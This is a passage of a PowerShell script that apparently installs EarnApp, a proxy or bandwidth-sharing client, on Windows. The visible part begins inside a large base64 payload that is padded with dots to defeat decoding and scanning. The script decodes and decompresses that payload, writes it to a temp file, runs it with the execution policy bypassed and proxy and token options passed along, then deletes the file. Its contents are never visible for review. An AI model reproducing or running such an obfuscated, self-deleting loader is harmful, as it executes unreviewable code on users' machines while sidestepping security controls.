i3upyzFoeF.S4p/sJ1dWOm/m8dH.PIdZ7HNKP4HRyt/s.1hpb4xPHO2OYk3DE.w0Yhy1/bNHl+0nYe.NvfPj5uN3d+
1PWOx.2+ygLkrZy0LJvu/1.ydKQPyJrSuCx/XK1.0e+Lm6IEzZdXirRz.jamsLUuurNwOEHOW.dF0SH6imc8gPigB8
.Ex7kmSxkrLaY7Bmj.9cBGiKorplam4Mrn.IVA5VL7yp+fBhFTB.zih5JnfurLVkfHGD.A82lAxJqGl4WI0Mf.Hbfe
tg4b+7Bb1oDl.DgpFkfEiseOWUSex.vpZH2siPpiLqaWq9.6Oo7B4J3LBfMuUCJ.YvlXyMjlqsOCoIkM.iqvu07nf/
gA0/eHz.BixWfCasZ7Y/11BM.xw/K9ufNe1fwbJ4F.TkDWmrWma2IJyshA.AAdMdq332abT5uoq.WUHj+JAVujIcqM
gG.ZxxRwLbQ+UAfTlaS.yHPqT72JOtnG7Vyu.FozG/w4NCdktAFCw.PvAugniNXczg8c7B.LiPzEIbxABiKexkZ.bN
t8BW+O8EtLZfeG.cc5IoOjAh6RrU36A.Tp0bK+1Mo9GTHTYj.GyRuus4xD3Ym0EH2.ymUig2epk1koZGRs.WHi2v+n
5Todsftxz.PvesLz7vbiPu/5RD.f+sFU54T3BofvwPh.4AxSkBn7Aw8wgTiz.VfbWg57EwRh6E2Ty.vI+eoH5d8J9Q
oSNV.Y2u5G3vd1pvvdKrP.ul5+6X1Rt3frG7LY.L+DOE4cVsIOiqTLz.bu222G5jv3Fga+4f.f3hF3+v8pdb9pmrd.
dBK2Tn8IjWbmYEtq.if7KwfaXTuivHGyu.3F8m8vor+9df2b/+.yv71H5P9K3FUAQjc.t/ncmzybQFhIgJSX.wgeX8
y6jNEpojXuj.GVyjhR+rwBEi5Yv+.dD9WMZIufUA5I/5F.ghr/kn/zEldUzksq.06zl2Vy0c+m6wP4X.YB4rTRt1fs
jVknKu.xI+8GXlXrCLecA65.TrGslXqJdAppGgMI.d3EHcP0YsdX94AID.rptWBWRRoFjnx7qz./nNM7v5ks7vkrlu
O.cdxcYUHQif99VmyG.XMuyZctSBireAnjj.64CVYloktt4p83gm.aP9iiawVOBcnyMbC.0mWayXWa3ZM2N+Rv.RFc
zNKTeD1D8tt4p.IKTEcXcQzYzGqu+9.YIreG5+CaennjQ2M.v5JQiTpFS1tCzmzv.5cP2c9k9XWZfeSzv.B++tzn9m
7iz+GJqc.xIbCoZtglP6rulif.QkYgJJJJGqPVUs9R.gAIaKfBcR3cMFYb6.2lALBUoEOUYWc6Qg.Za4tpQEkC+wpc
0gX.E06t2cuigt8kF4dy.QymvA3M9+oaXQB67.WZ1eJXGQVooXt52b.nrheH8MWl2cmo0a5.DJI+K58gDOZxDF2j.X
C6hr3mEzu8Ny1ne.PU/sNceHwR2oI4mq.FGBZu+BESmiRxSV6.WlL99da7tuLODUjz.DXe5zW7tha3AE5IV.1NANgv
G0Mwhvx4Yi.D0Wou1Jzl6m1e4Fa.OyzKFfg5VHZmuyrU.ihiLQyIlJD2PDKo6.kd5S4Pq4IJvQ4uEa.mEakUmuZobB
Ui+5Q.WerbV++s8NIascoV.pv3KCqlTSOBi0g8J.O1SHGenIuwOic51x.4SNZla6x4SgYslWR.wWmVlWps6I0CEqCX
.k+0T0SoR2gWM8Tbo.w/EQdECe1S0rJRcl.gEkQvxUL/9uQrhQa.9xLK9r0LWnANG2Q/.bEGGpVrkh1JMFdYB.1RYY
vUWS64u1jepk.myf2C3v9ngkYqzPU.RM5RPq6pkVu6xjn6.cKcaUgJgrog1nK5F.bhk/pQxw5bVHO2Gj.KpUYrM6Pf
SFhZEpQ.kZFUzLKHVvjM0mfu.2bBHIe69yYirSw3A.7fvxcBpO1jnEkmrz.Y8pSVZhJkpm0Zb3K.L+hvo5r5GU43Zf
0h.o+Ghb4dNxcQ/DcvX.XmhkSkeTmDztv4Ht.SJHMsDD8pghjjffG.AcWJZCVSFSsD5wyT.cly11XJBA5rAR9JI.xz
RkTt28OvinjOwp.VyPDByl1C1NkPjLX.I6WSRn0y7IA1EPWW.VCL4FkecxNc67xbh.CN3Dh4J+VaB0D/q7.2YC2s04
1oF/xBgzz.7HvL2Nth6P1KN5Q7.laNrf7vN43cnr08O.37Kj7tFBo9vqsJJO.O6XWOIOSdzbJY0Rq.m3Eg4Sfe0As0
+PDg.oxyKbOApaN3qtzp5.mAyTHQdoKRIj2A0H.QfT4ndmo992xI36f.+GkdwtLBzrVYp7nf.7DRarCTDMRy9edPa.
aTX22c1mdvzORNtO.Rwjxg6FBLSqEH1Kd.hLikLju63eWN11dI.tbzK7rOHkrpgsvwj.5nhI0G2R1cF9YnIa.g9Lkk
tC4rMMHNSJA.PqfPB7dD5bVtxX7e.UI4U6YdHmdQbJGPq.dHi0oxqJKlfJuICV.3qCZzw43wm21b54+.gV/PcWfUPh
4eHVLZ.jN1yROKxaO6U6frD.6V/lCGFKGRDFrbGO.dE8QeV666HDAKrin.neBffvrQtP0ICDvg.pdFkaZ21UUjbIe+
N.EtDwzIuZFeamXM+3./8z2n7B/AHldGUYi.4jbWtiKOLt4PoPVU.HwlqI9FHzx8y8Ybf.cmsMjcuAPhRU8xpc.Bhl
HY35/I346Ev15.yYSD8s7lmJoSr6zz.VDtL96jcSqweIwrI.8ANzC651qsPc3WW5.rPDu+tAoQEGd7N0o.XLh2M8gf
ZNWKDOMw.E2cAtMGIbcGVguLE.ef5Oc3GjK1ssIsq9.kRdcM0mDfUQuTYTR.UHGW6nMDO9tNLody.6ajcp2+y/w/tK
9S/.CooBAA==
'@

$uid = [System.Guid]::NewGuid().ToString('N').Substring(0, 8)
$tmp = "$env:TEMP\earnapp-win-$uid.ps1"

try {
    $clean = $PAYLOAD -replace '[\.\s]', ''
    $bytes = [System.Convert]::FromBase64String($clean)
    $msIn  = New-Object System.IO.MemoryStream(, $bytes)
    $gz    = New-Object System.IO.Compression.GZipStream($msIn, [System.IO.Compression.CompressionMode]::Decompress)
    $msOut = New-Object System.IO.MemoryStream
    $gz.CopyTo($msOut)
    $gz.Dispose()
    $msIn.Dispose()
    $decoded = $msOut.ToArray()
    $msOut.Dispose()
    [System.IO.File]::WriteAllBytes($tmp, $decoded)
    Write-Host "[+] Decoded: $($decoded.Length) bytes" -ForegroundColor Green
} catch {
    Write-Host "[!] Decode gagal: $_" -ForegroundColor Red
    Remove-Item $tmp -Force -EA SilentlyContinue
    exit 1
}

Write-Host "[*] Menjalankan installer..." -ForegroundColor Yellow
Write-Host ""

$ErrorActionPreference = "Continue"
try {
    $fwd = @("-NoProfile", "-ExecutionPolicy", "Bypass", "-File", $tmp)
    if ($ProxyInput)       { $fwd += @("-ProxyInput", $ProxyInput) }
    if ($EarnAppToken)     { $fwd += @("-EarnAppToken", $EarnAppToken) }
    if ($AuthMethod)       { $fwd += @("-AuthMethod", $AuthMethod) }
    if ($DeviceName)       { $fwd += @("-DeviceName", $DeviceName) }
    if ($ForceReconfigure) { $fwd += "-ForceReconfigure" }
    if ($NewNode)          { $fwd += "-NewNode" }
    if ($NoKillSwitch)     { $fwd += "-NoKillSwitch" }
    & "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe" @fwd
    exit $LASTEXITCODE
} finally {
    Remove-Item $tmp -Force -EA SilentlyContinue
}
